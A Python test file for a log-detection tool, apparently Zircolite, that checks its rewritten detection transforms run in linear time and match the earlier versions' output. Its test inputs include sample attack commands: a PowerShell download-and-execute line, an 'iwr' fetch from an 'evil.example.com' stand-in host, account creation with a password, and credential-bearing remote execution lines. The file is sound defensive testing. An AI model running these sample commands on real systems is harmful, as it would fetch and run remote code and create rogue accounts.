"""The shipped transforms must stay linear on crafted input and keep their output.

Several transforms under config/transforms/ used regexes such as ``a.*b.*c``,
``\\$\\{[^}]+\\}`` or two greedy ``.+`` around a token. On a crafted
CommandLine or ScriptBlockText value (tokens repeated with the closing part
left out) Python's backtracking engine spent seconds to hours on one value.
They were rewritten to do the same matching in linear time. Others compared or
decoded far more than the answer needed, and were rewritten to skip that work.

tests/fixtures/transforms_pre_redos/ keeps the previous version of each file
as the reference: on short inputs, where backtracking is cheap, both versions
must return exactly the same string.
"""

import argparse
import base64
import random
import re
import time
from pathlib import Path

import pytest

from zircolite.streaming import _RESTRICTED_BUILTINS, StreamingEventProcessor

ROOT = Path(__file__).parent.parent
NEW_DIR = ROOT / "config" / "transforms"
OLD_DIR = Path(__file__).parent / "fixtures" / "transforms_pre_redos"

# Largest CommandLine Windows accepts; ScriptBlockText is split into
# events well below it.
FIELD_MAX = 32767
# CPU seconds one worst-case value may cost. The previous versions took from
# about a second to hours at FIELD_MAX; the rewrites take milliseconds.
BUDGET = 1.0


@pytest.fixture(scope="module")
def processor():
    args = argparse.Namespace(all_transforms=False, transform_categories=None)
    return StreamingEventProcessor(
        config_file=str(ROOT / "config" / "config.yaml"), args_config=args
    )


def _func(processor, path):
    # Not _transform_value: it returns the input unchanged if the transform
    # raises, which would hide a rewrite that fails under the sandbox.
    func = processor._get_transform_func(path.read_text())
    assert func is not None, f"{path.name} did not compile"
    return func


def _fill(unit, size):
    return (unit * (size // len(unit) + 1))[:size]


def _two(first, second, size, share=0.4):
    head = int(size * share) // len(first) * len(first)
    return _fill(first, head) + _fill(second, size - head)


# (file, token alphabet for the differential run, worst-case inputs)
CASES = {
    "scriptblocktext_stagerdetect.py": (
        ["add-type", "ADD-Type", "dllimport", "kernel32", "ntdll", "iex", "IEX", "iex (",
         "iex(", "new-object net.webclient", "invoke-expression", "invoke-webrequest",
         "iwr", "invoke-restmethod", "frombase64string", ".load(", "amsi", "addscript",
         "begininvoke", "languagemode", "fulllanguage", "fulllanguagemode",
         "[powershell]::create()", "runspacefactory", "[system.reflection.assembly]::load",
         "[Reflection.Assembly]::Load", "appdomain.currentdomain", "definedynamicassembly",
         "definedynamicmodule", ".invoke("],
        [_two("add-type ", "dllimport ", FIELD_MAX), _fill("iex(", FIELD_MAX),
         _fill(".load(", FIELD_MAX), _fill("addscript ", FIELD_MAX),
         _fill("languagemode ", FIELD_MAX), _fill("invoke-expression ", FIELD_MAX)],
    ),
    "scriptblocktext_xorpatterns.py": (
        ["foreach", "ForEach", "for", "for (", "for(", "-bxor", "-BXOR", "[byte[]]",
         "[Byte[]]", "[System.Byte[]]", "0x35", "55", "170", "255", "0xAA", "12"],
        [_fill("for(", FIELD_MAX), _fill("foreach ", FIELD_MAX), _fill("[byte[]]", FIELD_MAX),
         _fill("[System.Byte[]]", FIELD_MAX)],
    ),
    "scriptblocktext_shellcodeindicators.py": (
        ["virtualalloc", "VirtualAlloc", "0x40", "page_execute", "PAGE_EXECUTE", "kernel32",
         "0x90, 0x90", "0x90,0x90", "0x90,", "0x90", "\\x90\\x90", "\\x90", "intptr", "IntPtr",
         "marshal.copy", "Marshal.Copy", "rtlmovememory", "CopyMemory", "marshal.allochglobal",
         "ntdll", "createthread"],
        [_fill("virtualalloc", FIELD_MAX), _fill("VirtualAlloc(", FIELD_MAX)],
    ),
    "scriptblocktext_networkiocs.py": (
        ["a", "ab", "-", "--", ".", ".com", ".COM", ".info", ".io", ".community", "_", "é",
         "K", "ſ", "1.2.3.4", "http://x", "evil", "-evil", "com", "net", ".net"],
        [_fill("a-", FIELD_MAX), _fill("ab-", FIELD_MAX), _fill("a", FIELD_MAX) + ".comx"],
    ),
    "scriptblocktext_obfuscationindicators.py": (
        ["${", "}", "${}", "$", "{", "`I", "`", "`1", "'a'+'b'", "'a' + 'b'", "'", "+", "-join", "-Join",
         "-f '", "-F\"", "-f", "-enc", "-EncodedCommand", "GzipStream", "frombase64string",
         "FromBase64String", "IO.Compression", "io.compression", "deflatestream", "MemoryStream"],
        [_fill("${", FIELD_MAX), _fill("${a", FIELD_MAX)],
    ),
    "scriptblocktext_packerindicators.py": (
        ["${", "}", "aaaaa", "aaaaaaaaaa", "$", "{", "convertto-securestring",
         "ConvertTo-SecureString", "-key", "-Key", "securestringtobstr", "gzipstream",
         "iex", "iex iex", "iexx", "invoke-expression", "io.compression.compressionmode",
         "DeflateStream", "frombase64string", "memorystream", "[char[]]", "[char]$_", "%{[char]$_}",
         "% { [char] $_ }", "[array]::reverse", ".Reverse()", "reverse", "-join [char[]]",
         "get-variable", "Set-Variable", "new-variable"],
        [_fill("${", FIELD_MAX), _fill("${aaaaaaaaaaaaaaaaa", FIELD_MAX),
         _fill("convertto-securestring ", FIELD_MAX)],
    ),
    "scriptblocktext_reflectionabuse.py": (
        ["system.reflection.assembly", "load(", "assembly", "[type]", "[Type]", "gettype(", "GetType(",
         "gettype", ".invoke(", ".Invoke(", "invokemember(", "getmethod(", "GetField(", "getproperty(",
         "getdelegateforcunctionpointer", "marshal.getdelegateforfunctionpointer", "delegate"],
        [_fill("gettype", FIELD_MAX), _fill("[type", FIELD_MAX), _fill(".invoke", FIELD_MAX)],
    ),
    "commandline_extracted_creds.py": (
        ["net", "net ", "user", "user ", "use ", "\\\\srv\\c$", "/USER:", "schtasks", "/U",
         "/U ", "/P", "/P ", "wmic", "/user:", "/password:", "psexec", "-u ", "-p ", "bob",
         '"bob"', '"a b"', '"x\\"y"', '"', "pw", "/Uab", "a/P"],
        [_fill("schtasks ", FIELD_MAX // 3) + " /U " + "a" * (FIELD_MAX - FIELD_MAX // 3),
         _fill("wmic ", FIELD_MAX // 3) + " /user:" + "a" * (FIELD_MAX - FIELD_MAX // 3),
         _fill("psexec ", FIELD_MAX // 3) + " -u " + "a" * (FIELD_MAX - FIELD_MAX // 3),
         _fill("net ", FIELD_MAX // 3) + " user " + "a" * (FIELD_MAX - FIELD_MAX // 3),
         _fill("schtasks /U a ", FIELD_MAX), _fill("psexec -u a -p", FIELD_MAX),
         "schtasks /P x /U " + "a" * FIELD_MAX, _fill('schtasks /U "', FIELD_MAX)],
    ),
    "commandline_concatdeobfuscate.py": (
        ["'", "'{0}", "'{1}'", "{0}", "{12}", "-f", "-f ", " -f", "'a'", ",", "+", "^",
         "`a", "%x:~0,1%", "'power'", "'shell'", "  "],
        ["'{0}" + " " * (FIELD_MAX - 4), _fill("'{0} ", FIELD_MAX),
         "'{0}" + _fill(" -f", FIELD_MAX)],
    ),
    "commandline_persistencecategory.py": (
        ["reg add", "reg  add", "set-itemproperty", "new-itemproperty", "\\run", "\\runonce",
         "\\run2", "\\environment\\", "path", ".lnk", "startup", "shell:startup",
         "schtasks /create"],
        [_two("reg add ", "\\environment\\", FIELD_MAX), _fill("reg add ", FIELD_MAX),
         _fill(".lnk", FIELD_MAX)],
    ),
    "commandline_datastaging.py": (
        ["zip", " zip ", "-r", "xcopy", " xcopy ", "/s", "/e", "copy", " copy ", "*.",
         "sqlcmd ", "-q", "-Q", "sqlite3 ", ".dump", "findstr", "dir", "find", "ls",
         "get-childitem", ".doc", ".docx", ".pem", ".pst", "rar a", "7z a", "robocopy"],
        [_fill("ls", FIELD_MAX), _fill(" copy ", FIELD_MAX), _fill(" xcopy ", FIELD_MAX),
         _fill("sqlcmd ", FIELD_MAX), _fill(" zip ", FIELD_MAX)],
    ),
    "image_typosquatdetect.py": (
        ["svchost", "svch0st", "lsass", "chrome", "chrorne", ".exe", ".EXE", ".com", "C:\\", "x64", "0", "1"],
        ["C:\\" + _fill("a", FIELD_MAX - 7) + ".exe", _fill("svch0st", FIELD_MAX)],
    ),
    "queryname_typosquatdetect.py": (
        ["paypal", "paypa1", "google", "microsoft", "rnicrosoft", ".com", ".co", ".uk", ".tk", "www.", "."],
        [_fill("a", FIELD_MAX - 4) + ".com", _fill("paypa1", FIELD_MAX - 3) + ".tk"],
    ),
    "commandline_entropyscore.py": (
        ["powershell", "-enc", "SQBFAFgA", "AAAAAAAA", "whoami", "\u6f22", "\u00e9"],
        [_fill("ab", FIELD_MAX), "".join(map(chr, range(0x4E00, 0x4E00 + 20000)))],
    ),
}

B64_FILES = [f"{field}_b64decoded.py" for field in ("commandline", "payload", "scriptblocktext", "servicefilename")]
CASES.update({name: (
    ["powershell -enc ", "V3JpdGUtSG9zdCBoZWxsbyB3b3JsZA==", "Microsoft/Windows/CurrentVersion",
     "AAAAAAAAAAAAAAAAAAAAAAAA", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "="],
    [_fill("A", FIELD_MAX), _fill("Microsoft/Windows/CurrentVersion ", FIELD_MAX),
     _fill("V3JpdGUtSG9zdCBoZWxsbyB3b3Js", FIELD_MAX)],
) for name in B64_FILES})

_FILLER = [" ", " ", "\n", "\t", "'", '"', "\\", "-", ".", "a", "X", "1", "_", "é",
           "$", "{", "}", "(", ")", ":", "/", ","]


def _random_inputs(alphabet, count, seed):
    rng = random.Random(seed)  # noqa: S311 -- reproducible test data
    values = []
    for _ in range(count):
        parts = []
        for _ in range(rng.randint(0, 12)):
            if rng.random() < 0.3:
                parts.append(rng.choice(_FILLER))
                continue
            token = rng.choice(alphabet)
            if " " in token and rng.random() < 0.3:
                # \s in a pattern matches a newline where '.' does not
                token = token.replace(" ", rng.choice(["\n", " \n", "\r\n"]), 1)
            parts.append(token)
        value = "".join(parts)
        values.append(value.upper() if rng.random() < 0.15 else value)
    return values


def _creds_inputs(count, seed):
    """Command lines shaped like the ones the credential patterns look for."""
    rng = random.Random(seed)  # noqa: S311 -- reproducible test data
    tools = ["net", "schtasks", "wmic", "psexec", "net use", "net user"]
    flags = ["/U", "/P", "/user:", "/password:", "-u", "-p", "user", "use", "/USER:",
             "\\\\srv\\c$"]
    tokens = ["bob", '"bob"', '"a b"', '"x\\"y"', '"open', '""', "a/P", "x", "p@ss", '"']
    spaces = [" ", "  ", "\t", "\n", ""]
    values = []
    for _ in range(count):
        parts = [rng.choice(tools) + " "] if rng.random() < 0.7 else []
        for _ in range(rng.randint(1, 9)):
            parts.append(rng.choice(rng.choice([tools, flags, flags, tokens, tokens, spaces])))
            parts.append(rng.choice(spaces))
        values.append("".join(parts))
    return values


def _look_alikes(names, wrap, count, seed):
    """Names within a few edits of the ones a look-alike check protects."""
    rng = random.Random(seed)  # noqa: S311 -- reproducible test data
    swaps = {"m": "rn", "w": "vv", "o": "0", "l": "1"}
    letters = "abcdefghijklmnopqrstuvwxyz01-"
    values = []
    for _ in range(count):
        name = list(rng.choice(names))
        for _ in range(rng.randint(0, 3)):
            at = rng.randrange(len(name))
            edit = rng.choice(["replace", "insert", "delete", "swap"])
            if edit == "replace":
                name[at] = rng.choice(letters)
            elif edit == "insert":
                name.insert(at, rng.choice(letters))
            elif edit == "swap":
                name[at] = swaps.get(name[at], name[at])
            elif len(name) > 1:
                del name[at]
        values.append(wrap.format("".join(name)))
    return values


def _base64_inputs(count, seed):
    """Base64 of text in the encodings chardet tells apart, and of plain noise."""
    rng = random.Random(seed)  # noqa: S311 -- reproducible test data
    encodings = ["ascii", "utf-8", "utf-8-sig", "utf-16", "utf-16-le", "utf-16-be", "latin-1"]
    values = []
    for _ in range(count):
        if rng.random() < 0.2:
            data = rng.randbytes(rng.randint(15, 90))
        else:
            alphabet = "abcdef ABC-:/.0123" + rng.choice(["", "\u00e9\u00e0", "\u6f22\u5b57", "\n\t"])
            text = "".join(rng.choice(alphabet) for _ in range(rng.randint(5, 60)))
            data = text.encode(rng.choice(encodings), "ignore")
        values.append(f"run {base64.b64encode(data).decode()} now")
    return values


def _protected_names(name):
    return re.findall(r"'([a-z0-9]{3,16})'", (NEW_DIR / name).read_text())


# Files whose interesting inputs random tokens seldom build
SHAPED_INPUTS = {
    "commandline_extracted_creds.py": lambda name: _creds_inputs(3000, seed=7),
    "image_typosquatdetect.py":
        lambda name: _look_alikes(_protected_names(name), "C:\\Windows\\{}.exe", 1500, seed=3),
    "queryname_typosquatdetect.py":
        lambda name: _look_alikes(_protected_names(name), "www.{}.com", 1500, seed=4),
    **{name: lambda name: _base64_inputs(1500, seed=len(name)) for name in B64_FILES},
}


REALISTIC = {
    "image_typosquatdetect.py": [
        ("C:\\Windows\\svch0st.exe", "TYPOSQUAT:svchost(HOMOGLYPH)"),
        ("C:\\Windows\\System32\\svchost.exe", ""),
    ],
    "queryname_typosquatdetect.py": [
        ("www.paypa1.com", "TYPOSQUAT_BANK:paypal(HOMOGLYPH,CHAR_SWAP)"),
        ("rnicrosoft.co.uk", "TYPOSQUAT_TECH:microsoft(HOMOGLYPH,CHAR_MANIP)"),
        ("www.paypal.com", ""),
    ],
    **{name: [
        ("x " + base64.b64encode("Write-Host hello world".encode(encoding)).decode(), "Write-Host hello world")
        for encoding in ("utf-8", "utf-16-le")
    ] + [
        ("HKLM/Microsoft/Windows/CurrentVersion", "b64_detected_cannot_decode"),
        ("nothing encoded", ""),
    ] for name in B64_FILES},
    "commandline_entropyscore.py": [
        ("cmd /c whoami", "MEDIUM:3.24"),
        ("a", "LOW:0.00"),
    ],
    "commandline_extracted_creds.py": [
        ("net user admin P@ssw0rd /add", "admin|P@ssw0rd"),
        ('net use \\\\dc01\\c$ /USER:CORP\\admin "S3cret pass"',
         '\\\\dc01\\c$|CORP\\admin|"S3cret pass"|S3cret pass'),
        ("schtasks /create /S host /U admin /P secret /TN t /TR x", "admin|secret"),
        ("wmic /node:host /user:admin /password:secret process call create x",
         "admin|secret"),
        ("psexec \\\\host -u admin -p secret cmd.exe", "admin|secret"),
        ("cmd.exe /c whoami", ""),
    ],
    "scriptblocktext_stagerdetect.py": [
        ("IEX (New-Object Net.WebClient).DownloadString('http://x/a')", "STAGER:STAGED_IEX"),
        ("Add-Type -TypeDefinition '[DllImport(\"kernel32.dll\")]'", "STAGER:WIN32_API"),
    ],
    "commandline_persistencecategory.py": [
        ('reg add "HKCU\\Environment\\" /v Path /d C:\\x', "PERSIST:DLL_SEARCH"),
        ("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x",
         "PERSIST:REG_RUN"),
    ],
    "commandline_datastaging.py": [
        ("cmd /c dir /s C:\\Users\\*.docx", "STAGING:FILE_HUNT"),
        ("sqlcmd -S db -Q \"select 1\"", "STAGING:DB_DUMP"),
    ],
    "commandline_concatdeobfuscate.py": [
        ("powershell ('{0}{1}' -f 'power','shell')", "DEOBF:FORMAT_OP"),
        ("powershell ('{0} {1}'-f'a','b')", "DEOBF:FORMAT_OP"),
    ],
    "scriptblocktext_networkiocs.py": [
        ("iwr http://evil.example.com/a.ps1", "URL:http://evil.example.com/a.ps1|DOMAIN:example.com"),
    ],
    "scriptblocktext_packerindicators.py": [
        ("${aaaaaaaaaaaa} ${bbbbbbbbbbbb}", "PACKER:INVOKE_OBFUSCATION"),
        ("ConvertTo-SecureString $s -Key $k", "PACKER:SECURESTRING"),
    ],
}


def test_every_rewritten_file_has_a_reference():
    assert sorted(p.name for p in OLD_DIR.glob("*.py")) == sorted(CASES)


@pytest.mark.parametrize("name", sorted(CASES))
def test_same_output_as_previous_version(processor, name):
    old = _func(processor, OLD_DIR / name)
    new = _func(processor, NEW_DIR / name)
    alphabet = CASES[name][0]
    values = _random_inputs(alphabet, 1500, seed=len(name))
    if name in SHAPED_INPUTS:
        values += SHAPED_INPUTS[name](name)
    values += [value for value, _ in REALISTIC.get(name, [])]
    differ = [(v, old(v), new(v)) for v in values if old(v) != new(v)]
    assert differ == [], f"{name}: first differences {differ[:3]}"


@pytest.mark.parametrize(
    "name,value,expected",
    [(name, value, expected) for name, rows in sorted(REALISTIC.items()) for value, expected in rows],
)
def test_realistic_values(processor, name, value, expected):
    assert _func(processor, NEW_DIR / name)(value) == expected


@pytest.mark.parametrize("name", sorted(CASES))
def test_worst_case_is_fast(processor, name):
    new = _func(processor, NEW_DIR / name)
    for value in CASES[name][1]:
        started = time.process_time()
        new(value)
        spent = time.process_time() - started
        assert spent < BUDGET, f"{name} spent {spent:.2f}s CPU on a {len(value)}-char value"


# Under re.IGNORECASE a pattern's i also matches dotless and dotted I, its s
# the long s and its k the Kelvin sign; str.lower() maps none of them to
# ASCII. A shortcut that tests a lowercased copy for a keyword must not
# decide differently from the regex it stands in front of.
_FOLDED = {"i": ["\u0131", "\u0130"], "s": ["\u017f"], "k": ["\u212a"]}
_KEYWORD_VALUES = [
    "Add-Type -TypeDefinition '[DllImport(\"kernel32.dll\")]' VirtualAlloc(0, 4096, 0x3000, 0x40)",
    "$b = [byte[]](1..9); foreach ($x in $b) { $x -bxor 0x35 }; for ($i=0) { $b[$i] -bxor 55 }",
    "cmd /c zip -r out.zip C:\\Users && xcopy /s C:\\a D:\\b && copy *.docx D:\\x && sqlcmd -S db -Q x",
    "sqlite3 db .dump; dir /s *.pdf; findstr /s password *.key",
    "net user admin P@ss /add; schtasks /create /U bob /P pw; wmic /user:x /password:y; psexec -u a -p b",
    "iwr http://evil.example.com/a.ps1; resolve evil.info; 10.0.0.5",
    "[Type]$t = $x.GetType(); $m.Invoke($null, 1); $t.InvokeMember('a'); $t.GetField('b'); $t.GetProperty('c')",
    "Marshal.Copy($b, 0, [IntPtr]$p, 9); RtlMoveMemory; Marshal.AllocHGlobal(9); Marshal.GetDelegateForFunctionPointer",
    "GzipStream IO.Compression.CompressionMode DeflateStream MemoryStream FromBase64String",
    "'a' -join 'b'; '{0}' -f 'x'; powershell -enc AAAA",
    "Invoke-Expression 1; iex 2; Set-Variable a; New-Variable b; Get-Variable c; $a.Reverse()",
    "[Reflection.Assembly]::Load($b); [AppDomain]::CurrentDomain; DefineDynamicModule; RunspaceFactory; amsi",
]


def _folded_variants(value):
    out = [value]
    for ascii_char, folds in _FOLDED.items():
        for fold in folds:
            out.append(value.replace(ascii_char, fold))
            out.append(value.replace(ascii_char.upper(), fold))
    return out


@pytest.mark.parametrize("name", sorted(CASES))
def test_case_folded_keywords_decide_as_before(processor, name):
    old = _func(processor, OLD_DIR / name)
    new = _func(processor, NEW_DIR / name)
    values = [v for value in _KEYWORD_VALUES for v in _folded_variants(value)]
    differ = [(v, old(v), new(v)) for v in values if old(v) != new(v)]
    assert differ == [], f"{name}: first differences {differ[:3]}"


def test_entropy_of_many_distinct_characters_costs_no_more(processor):
    """Counting each character with a search of its own is quadratic here."""
    value = "".join(map(chr, range(0x4E00, 0x4E00 + 20000)))

    def cost(func):
        spent = []
        for _ in range(3):
            started = time.process_time()
            func(value)
            spent.append(time.process_time() - started)
        return min(spent)

    name = "commandline_entropyscore.py"
    assert cost(_func(processor, NEW_DIR / name)) < 4 * cost(_func(processor, OLD_DIR / name))


def _calls(monkeypatch, module, names, func, value):
    """How often a transform calls these functions of a sandbox module."""
    stand_in = _RESTRICTED_BUILTINS[module]
    calls = []

    def counted(name, original):
        return staticmethod(lambda *args, **kwargs: calls.append(name) or original(*args, **kwargs))

    with monkeypatch.context() as patch:
        for name in names:
            patch.setattr(type(stand_in), name, counted(name, getattr(stand_in, name)))
        func(value)
    return len(calls)


@pytest.mark.parametrize("name", B64_FILES)
def test_runs_that_cannot_be_text_never_reach_chardet(processor, monkeypatch, name):
    """Paths and long identifiers look like Base64; chardet is slow to say no."""
    rng = random.Random(11)  # noqa: S311 -- reproducible test data
    value = " ".join(base64.b64encode(rng.randbytes(18)).decode() for _ in range(300))
    before, after = (_calls(monkeypatch, "chardet", ["detect"], _func(processor, folder / name), value)
                     for folder in (OLD_DIR, NEW_DIR))
    assert (before, after) == (300, 0)


@pytest.mark.parametrize("name", [f"scriptblocktext_{kind}.py" for kind in (
    "obfuscationindicators", "packerindicators", "reflectionabuse", "shellcodeindicators")])
def test_a_script_without_any_keyword_costs_no_regex(processor, monkeypatch, name):
    value = _fill("function Get-Report { param($Path) Write-Output (Test-Path $Path) }\n", FIELD_MAX)
    before, after = (_calls(monkeypatch, "re", ["search", "findall"], _func(processor, folder / name), value)
                     for folder in (OLD_DIR, NEW_DIR))
    assert before > 3
    assert after == 0


def test_network_iocs_list_domains_in_order(processor):
    """The order of a set follows the hash seed, so two runs would disagree."""
    func = _func(processor, NEW_DIR / "scriptblocktext_networkiocs.py")
    assert func("ping b.com a.net c.org a.net") == "DOMAIN:b.com|DOMAIN:a.net|DOMAIN:c.org"

    names = [f"host{n}.com" for n in range(25)]
    assert func(" ".join(names)) == "|".join(f"DOMAIN:{name}" for name in names[:20])
